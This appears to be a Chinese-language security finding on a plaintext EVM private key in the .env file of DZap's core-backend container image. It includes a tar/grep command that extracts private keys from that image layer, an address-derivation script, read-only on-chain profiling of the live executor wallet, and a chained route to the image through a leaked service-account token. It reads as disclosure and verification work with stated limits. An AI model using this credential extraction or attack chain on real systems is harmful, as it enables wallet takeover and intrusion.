# DZap core-backend /workspace/.env 明文 DZAP_EXECUTOR_PRIVATE_KEY → 链上活跃执行 EOA

**一句话**：托管容器私有镜像的 `/workspace/.env` 里 `DZAP_EXECUTOR_PRIVATE_KEY` 是明文 32 字节 EVM 私钥；
离线推导得 EOA `0x16493e5549b3008ecc3f23f29171f85a455eadfc`，该地址在 Base(8453) 已发出 **310 笔**交易（nonce=310）、
Ethereum(1) nonce=2 ⇒ 它是线上仍在跑的执行账户，不是废弃地址。私钥泄露 = 接管该地址后续全部入账与执行身份。

- vuln_class：info-expose（凭据泄露）
- 严重度：medium（当前余额 dust，但身份活跃；若改为沉淀地址同法可判 high/critical）
- 与同族条目的关系（同一份 .env，三条并列，可组合）：
  - kb#28970 —— 同层 `*_DATABASE_URL` → 4 条 Mongo Atlas 生产 DSN（只读）
  - kb#28972 —— 同层 `MESSAGE_SIGN_PRIVATE_KEY` → zap-validator 服务间鉴权伪造
  - **本条** —— `DZAP_EXECUTOR_PRIVATE_KEY` → 链上执行 EOA 身份（另一把 key、另一个利用面）

---

## 1. 前置条件

| 项 | 要求 | 说明 |
|---|---|---|
| 私钥来源 | core-backend 镜像 `/workspace/.env` | 拉层手法：kb#28801（零鉴权 MCP 取容器 SA token）→ Artifact Registry Bearer |
| 依赖 | `pip install pycryptodome` | 只需要 `Crypto.Hash.keccak`；ECDSA 用纯整数实现，不需要 web3/eth-account |
| 出网 | 能直连公共 RPC（base / ethereum publicnode 或任意等价节点） | **必须直连**：走 mitm/平台代理会 TLS 失败或被改写 → 全阴性假结论 |
| 账号 | 零账号 / 零 Cookie / 零 API Key | 链上查询是公开只读 |
| 红线 | **零签名、零广播** | 只允许 eth_getBalance / eth_getTransactionCount / eth_call；绝不发 eth_sendRawTransaction |

---

## 2. 从 .env 取私钥（前置链）

```bash
# 只在管道里取行，不落盘整层
tar -xzf core-backend_layer.tar.gz -O --wildcards '*/workspace/.env' \
  | grep -aE '^(DZAP_EXECUTOR_PRIVATE_KEY|MESSAGE_SIGN_PRIVATE_KEY|MESSAGE_VERIFY_PUBLIC_KEY)='
# 值形如 0x + 64 hex；若不带 0x 也常见，按 int(v,16) 处理即可
```

关键设计：**不要**只推一把 key 就下结论。用同文件里已知的一对
（`MESSAGE_SIGN_PRIVATE_KEY` ↔ `MESSAGE_VERIFY_PUBLIC_KEY`）先做逐字符自校，
证明你的推导器没写错（keccak 选错成 NIST SHA3 是最常见的错法），再去推目标私钥。

---

## 3. 离线推导 EOA：`derive_eoa.py`

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
从 .env 读 EVM 私钥 → 推导 EOA 地址；并用同文件内另一对 key 做逐字符自校。
纯整数 secp256k1 + keccak256；私钥只在内存，不打印、不落盘。

用法:
  python3 derive_eoa.py --env-file .env
  python3 derive_eoa.py --env-file .env --key-name DZAP_EXECUTOR_PRIVATE_KEY
依赖: pip install pycryptodome
"""
import argparse
import sys

from Crypto.Hash import keccak

P  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N  = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
Gx = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
Gy = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8


def inv(a, m):
    return pow(a, m - 2, m)


def ec_add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    if p[0] == q[0] and (p[1] + q[1]) % P == 0:
        return None
    if p == q:
        lam = (3 * p[0] * p[0]) * inv(2 * p[1], P) % P
    else:
        lam = (q[1] - p[1]) * inv(q[0] - p[0], P) % P
    x = (lam * lam - p[0] - q[0]) % P
    y = (lam * (p[0] - x) - p[1]) % P
    return (x, y)


def ec_mul(k, pt=(Gx, Gy)):
    r = None
    while k:
        if k & 1:
            r = ec_add(r, pt)
        pt = ec_add(pt, pt)
        k >>= 1
    return r


def keccak256(b):
    h = keccak.new(digest_bits=256)   # ★ Keccak-256，不是 hashlib.sha3_256
    h.update(b)
    return h.digest()


def priv_to_addr(pk_hex):
    k = int(pk_hex, 16)
    if not (0 < k < N):
        raise ValueError("private key out of range")
    x, y = ec_mul(k)
    pub = x.to_bytes(32, "big") + y.to_bytes(32, "big")   # 未压缩点去掉 0x04 前缀
    return "0x" + keccak256(pub)[-20:].hex()


def load_env(path):
    d = {}
    for line in open(path, encoding="utf-8", errors="replace"):
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        d[k.strip()] = v.strip().strip('"').strip("'")
    return d


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--env-file", default=".env")
    ap.add_argument("--key-name", default="DZAP_EXECUTOR_PRIVATE_KEY")
    ap.add_argument("--sign-key-name", default="MESSAGE_SIGN_PRIVATE_KEY")
    ap.add_argument("--verify-name", default="MESSAGE_VERIFY_PUBLIC_KEY")
    a = ap.parse_args()
    env = load_env(a.env_file)

    sk, vp = env.get(a.sign_key_name), env.get(a.verify_name)
    if sk and vp:
        got = priv_to_addr(sk)
        ok = got.lower() == vp.lower()
        print("[selfcheck] %s -> %s  ==  %s : %s" % (a.sign_key_name, got, vp, ok))
        if not ok:
            sys.exit("derivation self-check FAILED —— 推导器或文件有问题，停止，不要盲信后续结果")

    pk = env.get(a.key_name)
    if not pk:
        sys.exit("key %s not found in %s" % (a.key_name, a.env_file))
    print("[+] %s -> %s" % (a.key_name, priv_to_addr(pk)))


if __name__ == "__main__":
    main()
```

实测输出（本目标）：

```
[selfcheck] MESSAGE_SIGN_PRIVATE_KEY -> 0x052cd9f3…d9ef1  ==  0x052cd9f3…d9ef1 : True
[+] DZAP_EXECUTOR_PRIVATE_KEY -> 0x16493e5549b3008ecc3f23f29171f85a455eadfc
```

---

## 4. 链上只读画像：`onchain_profile.py`

目的不是"证明地址存在"，而是回答三件事：**是否在跑 / 有多少钱 / 是不是沉淀地址**。

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
对给定 EOA 做两链只读画像：原生币余额、nonce、指定 ERC20 的 balanceOf。
零签名零广播；强制直连（ProxyHandler({})）；批量 JSON-RPC，串行、≤2 req/s。

用法: python3 onchain_profile.py --addr 0x16493e5549b3008ecc3f23f29171f85a455eadfc
"""
import argparse
import json
import time
import urllib.request

OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))   # ★ 强制直连

RPC = {
    "base":     "https://base.publicnode.com",
    "ethereum": "https://ethereum-rpc.publicnode.com",
}
TOKENS = {
    "base":     {"USDC": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
                 "WETH": "0x4200000000000000000000000000000000000006"},
    "ethereum": {"USDC": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48",
                 "USDT": "0xdAC17F958D2ee523a2206206994597C13D831ec7",
                 "WETH": "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2"},
}


def rpc(url, payload, timeout=20):
    req = urllib.request.Request(
        url, data=json.dumps(payload).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with OPENER.open(req, timeout=timeout) as r:
        return json.loads(r.read().decode())


def batch(url, calls):
    payload = [{"jsonrpc": "2.0", "id": i, "method": m, "params": p}
               for i, (m, p) in enumerate(calls)]
    out = rpc(url, payload)
    out.sort(key=lambda x: x["id"])
    return out


def balance_of_call(token, holder):
    # balanceOf(address) selector 0x70a08231 + 32 字节左补零地址
    data = "0x70a08231" + "0" * 24 + holder.lower().replace("0x", "")
    return ["eth_call", [{"to": token, "data": data}, "latest"]]


def profile(chain, addr):
    url = RPC[chain]
    calls = [("eth_blockNumber", []),
             ("eth_getBalance", [addr, "latest"]),
             ("eth_getTransactionCount", [addr, "latest"])]
    for sym, tok in TOKENS[chain].items():
        calls.append(balance_of_call(tok, addr))
    res = batch(url, calls)
    print("== %s ==" % chain)
    print("  block      :", int(res[0]["result"], 16))
    print("  balance    :", int(res[1]["result"], 16), "wei")
    print("  nonce      :", int(res[2]["result"], 16))
    for i, sym in enumerate(TOKENS[chain]):
        raw = int(res[3 + i]["result"], 16)
        if raw:
            print("  %-4s       : %d (raw)" % (sym, raw))
    time.sleep(0.5)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--addr", required=True)
    a = ap.parse_args()
    addr = a.addr if a.addr.startswith("0x") else "0x" + a.addr
    for chain in RPC:
        profile(chain, addr)


if __name__ == "__main__":
    main()
```

实测取值（本目标，两次独立快照一致）：

| 链 | block | 原生币余额 | nonce | ERC20 |
|---|---|---|---|---|
| Base 8453 | 56687157 (0x3610bf5) | 87661347481 wei (0x1469060299) | **310** (0x136) | USDC 1579 raw (0.001579 USDC) |
| Ethereum 1 | 26402368 (0x192de40) | 618365382600 wei (0x8ff972efc8) | 2 (0x2) | USDC/WETH/USDT 全 0 |

---

## 5. 判据（三条同时成立才算"私钥对应一个真实活跃账户"）

1. **推导器自校通过**：同文件内 `MESSAGE_SIGN_PRIVATE_KEY` 推出的地址与 `MESSAGE_VERIFY_PUBLIC_KEY` **逐字符相等**。
   不过这一步就说明你的 keccak/曲线实现有问题，后面所有结论都不可信。
2. **目标地址 nonce > 0**：nonce 是"该地址作为发送方上链过的笔数"，无法伪造，是"账户活跃"最硬的证据
   （本例 Base 310 ⇒ 线上在跑；若为 0 则只是"曾经生成过的地址"，影响面要降级）。
3. **余额与代币余额可读**：即使全为 0/dust 也成立（说明地址在链上有状态），但影响分级要看数额：
   dust ⇒ medium；有可观余额 ⇒ high/critical。

可选增强：用 `eth_getCode(addr) == "0x"` 证明它是 EOA 而非合约；用同目标 KMS 轨地址
（gaslessExecutor / destChainRelayer / feeVerifier）做**地址不等对照**，说明泄露的是哪条执行轨。

---

## 6. 失败时的常见原因（按命中率排序）

| 现象 | 根因 | 处理 |
|---|---|---|
| 推导出的地址与 `MESSAGE_VERIFY_PUBLIC_KEY` 差几位 | 用了 `hashlib.sha3_256`（NIST SHA3）而不是 **Keccak-256** | 换 `Crypto.Hash.keccak`；两者 padding 不同，结果完全不同 |
| 同上 | 公钥把 `0x04` 前缀也一起 hash 了 | 只 hash `x(32) + y(32)` 共 64 字节 |
| 同上 | 私钥值带引号/带 `0x`/长度不足 64 hex | `int(v, 16)` 前先 `strip('"\'')`；不足 64 位说明是占位或截断 |
| `ValueError: private key out of range` | 取到的是公钥/地址而不是私钥，或环境变量名写错 | 打印 key 名的长度（66/64）确认，别打印值 |
| RPC 全部超时 / TLS EOF | 走了 mitm/平台代理 | `ProxyHandler({})` / `curl --noproxy '*'` |
| `eth_call` 返回 `0x` | token 地址在该链不存在，或 `balanceOf` 编码时地址没左补零到 32 字节 | 用 `"0"*24 + addr_hex`；先确认 token 合约地址是该链的 |
| 公共节点 429 | 批量请求过大/太快 | 每批 2–3 条，串行 ≤2 req/s，失败退避重试 |
| 只拿到 `admin/local/config`（换到 DB 场景时） | 与私钥无关，是另一类问题 | 见 kb#28970 的排查表 |

---

## 7. 红线

- **零签名、零广播**：本条只推导地址与读状态；私钥不用于签任何消息/交易，不发 `eth_sendRawTransaction`。
- 私钥只在进程内存，**不打印、不落盘、不进报告**；正文与描述一律 `<REDACTED>`。
- 不构造任何"用该 key 取财"的 calldata；需要证明控制权时，只做离线 `MESSAGE_VERIFY_PUBLIC_KEY` 自校，不做链上验签交易。
- 不导出、不批量拉取与该地址关联的第三方交易对手信息。

---

## 8. 溯源

- finding_id=3462 / task#233，finding_checks.verdict=verified、findings.status=confirmed。
- 证据工件：`/root/artex/data/tasks/233/i125680/{derive_eoa.py, onchain_profile.py}`；
  私钥源文件 `.../i125128/layers/core-backend/files/L09__workspace__.env`（仅本地读取，未回传）。
- 同目标可组合弹药：kb#28801（取容器 SA token）、kb#28970（同层 Mongo DSN）、kb#28972（同层 MESSAGE_SIGN_PRIVATE_KEY → validator 鉴权伪造）。